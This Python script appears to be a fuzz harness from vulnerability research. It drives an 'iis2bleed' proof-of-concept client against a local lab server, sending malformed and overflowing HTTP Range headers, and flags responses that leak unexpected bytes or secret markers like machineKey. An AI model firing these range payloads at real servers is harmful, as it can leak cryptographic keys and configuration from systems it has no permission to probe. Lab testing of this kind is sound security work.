"""Range-shape fuzzer: uses the PoC's H2Client against the lab vehicle and
flags any part whose data does not exactly equal vehicle[start:end+1]."""
import sys
sys.path.insert(0, "/home/machine/Downloads/iis2bleed")
import iis2bleed_core as core

HOST, PORT, VEH = "127.0.0.1", 18443, "/iis2bleed/vehicle.bin"

def main():
    cli = core.H2Session(HOST, PORT, tls=True, timeout=20.0, insecure=True,
                       max_body=4 * 1024 * 1024)
    try:
        st, hdr, body = cli.get(VEH)
        assert st == 200, st
        vehicle = body
        size = len(vehicle)
        print(f"vehicle {VEH}: {size} bytes")
        cli.get(VEH)
        cli.get(VEH)
        specs = [
            f"bytes={size}-,256-",
            f"bytes={size}-,{size}-",
            f"bytes={size}-,0-",
            f"bytes={size}-,{size-1}-",
            f"bytes={size+1}-,256-",
            f"bytes={size+100}-,256-",
            f"bytes=0-,{size}-",
            f"bytes=0-15,{size}-",
            f"bytes=0-15,{size}-,100-115",
            f"bytes=0-15,100-115,{size}-",
            f"bytes=0-15,{size}-,{size}-,100-115",
            f"bytes=0-15,{size+1}-,100-115",
            f"bytes=0-15,{size}-0,100-115",
            f"bytes={size}-0,256-",
            f"bytes=0-{size+50}",
            f"bytes=0-{2**63}",
            f"bytes=0-{2**64-1}",
            f"bytes={2**63}-",
            f"bytes={2**64-1}-",
            f"bytes=18446744073709551616-",
            f"bytes=99999999999999999999999-",
            f"bytes=-256",
            f"bytes={size}-, 256-",
            f"bytes={size}-,256-, ",
            f"bytes={size}-,256-4096",
            f"bytes={size}-,256-{2**64-1}",
            f"bytes=0-15,100-115",
            "bytes=0-0,1-1,2-2,3-3,4-4,5-5,6-6,7-7,8-8,9-9",
            f"bytes=0-15,100-115,{size}-",
            f"bytes=0-15,{size}-,100-115,{size}-",
        ]
        for spec in specs:
            try:
                st, hdr, body = cli.get(VEH, [("range", spec)])
            except Exception as e:
                print(f"[{spec}] EXC {e}")
                continue
            parts = core.parse_byte_ranges(body, hdr.get("content-type"))
            anomalies = []
            summary = []
            for p in parts or []:
                rng, data = p.range, p.data
                if rng is None:
                    anomalies.append("no content-range")
                    summary.append(f"?({len(data)}B)")
                    continue
                start, end, total = rng
                summary.append(f"{start}-{end} ({len(data)}B)")
                if end < start:
                    anomalies.append(f"WRAPPED range {start}-{end}")
                expected = vehicle[start:end + 1] if start < size else b""
                if data != expected:
                    anomalies.append(
                        f"MISMATCH {start}-{end}: got {len(data)}B, "
                        f"expected {len(expected)}B")
                if b"machineKey" in data or b"<configuration" in data \
                        or b"IIS2BLEED" in data:
                    anomalies.append("SECRET MARKER IN DATA")
            if parts is None:
                cr = hdr.get("content-range", "")
                summary.append(f"single-part ct={hdr.get('content-type','')[:40]} cr={cr}")
            flag = "  <<< " + "; ".join(anomalies) if anomalies else ""
            print(f"[{spec}] {st} parts={len(parts) if parts is not None else '-'} "
                  f"{' | '.join(summary)}{flag}")
    finally:
        cli.close()

main()
